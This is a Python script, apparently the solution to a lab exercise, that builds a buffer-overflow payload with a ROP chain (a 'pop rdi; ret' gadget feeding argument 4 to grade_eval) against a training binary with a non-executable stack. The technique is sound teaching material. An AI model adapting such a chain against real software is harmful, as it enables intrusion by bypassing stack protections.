#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx (ROP).

dark-calc-nx has the same layout as dark-calc -- expression[16] at rbp-0x10,
so the saved return address sits at offset 24 -- but it is linked with an
non-executable stack, so shellcode cannot run.  Instead we chain existing
code fragments ("gadgets") that already live in the executable segment:

    pop rdi; ret     0x401a33   <- __libc_csu_init+99
    grade_eval       0x401978   <- prints only when its argument is 4

Chain:

    offset  0  b"A" * 24            expression[16] + saved rbp
    offset 24  0x000000000000401a33  pop rdi; ret
    offset 32  0x000000000000000004  -> rdi (the grade argument)
    offset 40  0x0000000000401978    grade_eval
"""
import struct
import sys

FILLER = 24              # expression[16] + saved rbp
POP_RDI_RET = 0x401A33   # __libc_csu_init+99
GRADE_EVAL = 0x401978


def qword(value):
    return struct.pack("<Q", value)


# The top byte of GRADE_EVAL is 0x00 anyway, so the last byte is dropped and the
# NUL appended by gets() completes the address.  47 bytes instead of 48 keeps
# the payload clear of the page that can sit right behind the return address.
payload = (
    b"A" * FILLER
    + qword(POP_RDI_RET)
    + qword(4)
    + qword(GRADE_EVAL)[:7]
    + b"\n"
)

sys.stdout.buffer.write(payload)
